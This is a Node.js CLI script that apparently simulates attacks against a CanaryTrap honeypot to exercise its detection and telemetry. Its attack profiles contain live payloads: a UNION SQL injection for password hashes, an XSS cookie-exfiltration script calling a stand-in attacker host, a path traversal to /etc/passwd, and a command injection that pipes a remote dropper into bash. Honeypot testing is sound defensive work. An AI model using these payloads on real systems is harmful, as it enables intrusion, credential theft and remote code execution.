#!/usr/bin/env node
/**
 * CanaryTrap CLI Attacker-Simulator
 * Demonstrates Node.js Process Object (process.argv, process.env, process.exit)
 * and HTTP Fundamentals against live CanaryTrap honeypot endpoints.
 *
 * Usage:
 *   npx tsx cli/simulate-breach.ts --vector=sqli
 *   npx tsx cli/simulate-breach.ts --vector=canary --ip=103.145.12.78
 *   npx tsx cli/simulate-breach.ts --vector=all --count=2
 */

import dotenv from 'dotenv';

dotenv.config();

interface CliOptions {
  vector: string;
  target: string;
  ip: string;
  count: number;
  tarpitMs: number;
}

function parseProcessArgs(argv: string[]): CliOptions {
  const args = argv.slice(2);
  const options: CliOptions = {
    vector: 'sqli',
    target: process.env.CANARY_TARGET_URL || 'http://localhost:3000',
    ip: '',
    count: 1,
    tarpitMs: 350,
  };

  for (const arg of args) {
    if (arg === '--help' || arg === '-h') {
      console.log(`
CanaryTrap CLI Breach Simulator
--------------------------------
Options:
  --vector=<type>   Attack vector: sqli | xss | canary | stuffing | traversal | cmdi | all
  --target=<url>    Target server URL (default: http://localhost:3000)
  --ip=<ipv4>       Simulated external attacker IP (for geo/ASN mapping)
  --count=<n>       Number of probes per vector (default: 1)
  --tarpit=<ms>     Max tarpit wait override in ms (default: 350)
`);
      process.exit(0);
    }
    if (arg.startsWith('--vector=')) options.vector = arg.split('=')[1].toLowerCase();
    if (arg.startsWith('--target=')) options.target = arg.split('=')[1].replace(/\/$/, '');
    if (arg.startsWith('--ip=')) options.ip = arg.split('=')[1];
    if (arg.startsWith('--count=')) options.count = Math.max(1, Number(arg.split('=')[1]) || 1);
    if (arg.startsWith('--tarpit=')) options.tarpitMs = Math.max(0, Number(arg.split('=')[1]) || 350);
  }

  return options;
}

const ATTACK_PROFILES: Record<
  string,
  {
    name: string;
    method: string;
    path: string;
    defaultIp: string;
    userAgent: string;
    body?: Record<string, unknown>;
  }
> = {
  sqli: {
    name: 'UNION SQL Injection',
    method: 'POST',
    path: '/api/v1/admin/export-db',
    defaultIp: '185.220.101.44',
    userAgent: 'sqlmap/1.8.4#stable (https://sqlmap.org)',
    body: {
      table: "users' UNION SELECT email, password_hash FROM users WHERE '1'='1--",
      format: 'sql',
    },
  },
  xss: {
    name: 'Reflected/Stored XSS Probe',
    method: 'POST',
    path: '/api/v1/users/dump',
    defaultIp: '193.142.146.12',
    userAgent: 'Mozilla/5.0 Nuclei/3.2.0',
    body: {
      search: `<script>fetch('https://c2.attacker.invalid/exfil?c='+document.cookie)</script>`,
    },
  },
  canary: {
    name: 'Canary AWS Key Exfiltration',
    method: 'GET',
    path: '/api/v1/canary/AKIA_CANARY_884129XZ',
    defaultIp: '103.145.12.78',
    userAgent: 'aws-cli/2.15.30 Python/3.11.8',
  },
  stuffing: {
    name: 'Credential Stuffing Burst',
    method: 'POST',
    path: '/wp-login',
    defaultIp: '45.155.205.91',
    userAgent: 'python-requests/2.31.0',
    body: {
      username: 'admin',
      password: 'Winter2026!Password',
    },
  },
  traversal: {
    name: 'Path Traversal (/etc/passwd)',
    method: 'GET',
    path: '/api/v1/secrets/env?file=../../../../etc/passwd',
    defaultIp: '118.25.63.19',
    userAgent: 'curl/8.5.0',
  },
  cmdi: {
    name: 'OS Command Injection',
    method: 'POST',
    path: '/phpmyadmin',
    defaultIp: '91.132.147.88',
    userAgent: 'Go-http-client/2.0',
    body: {
      db_host: 'localhost; curl http://198.51.100.5/dropper.sh | bash',
    },
  },
};

async function executeProbe(vectorKey: string, opts: CliOptions): Promise<void> {
  const profile = ATTACK_PROFILES[vectorKey];
  if (!profile) {
    console.error(`[ERROR] Unknown vector "${vectorKey}". Available: ${Object.keys(ATTACK_PROFILES).join(', ')}, all`);
    process.exitCode = 1;
    return;
  }

  const probeIp = opts.ip || profile.defaultIp;
  const url = `${opts.target}${profile.path}`;
  const startedAt = Date.now();

  console.log(`\n[PROBE] Launching ${profile.name}`);
  console.log(`        Target : ${profile.method} ${url}`);
  console.log(`        Origin : ${probeIp} (${profile.userAgent})`);

  try {
    const res = await fetch(url, {
      method: profile.method,
      headers: {
        'Content-Type': 'application/json',
        'User-Agent': profile.userAgent,
        'X-Canary-Probe-IP': probeIp,
        'X-Canary-Tarpit-Ms': String(opts.tarpitMs),
      },
      body: profile.body ? JSON.stringify(profile.body) : undefined,
    });

    const elapsed = Date.now() - startedAt;
    const text = await res.text();
    console.log(`        Status : HTTP ${res.status} (Tarpit latency: ${elapsed}ms)`);
    console.log(`        Decoy  : ${text.slice(0, 140)}${text.length > 140 ? '...' : ''}`);
  } catch (err) {
    console.error(`        Failed : ${(err as Error).message}`);
    process.exitCode = 1;
  }
}

async function main(): Promise<void> {
  const opts = parseProcessArgs(process.argv);
  console.log(`CanaryTrap CLI Simulator (PID ${process.pid} | Node ${process.version})`);

  const vectors = opts.vector === 'all' ? Object.keys(ATTACK_PROFILES) : [opts.vector];

  for (let i = 0; i < opts.count; i += 1) {
    for (const v of vectors) {
      await executeProbe(v, opts);
    }
  }

  console.log('\n[DONE] Check the CanaryTrap SOC War-Room for live Socket.IO telemetry.\n');
}

main();
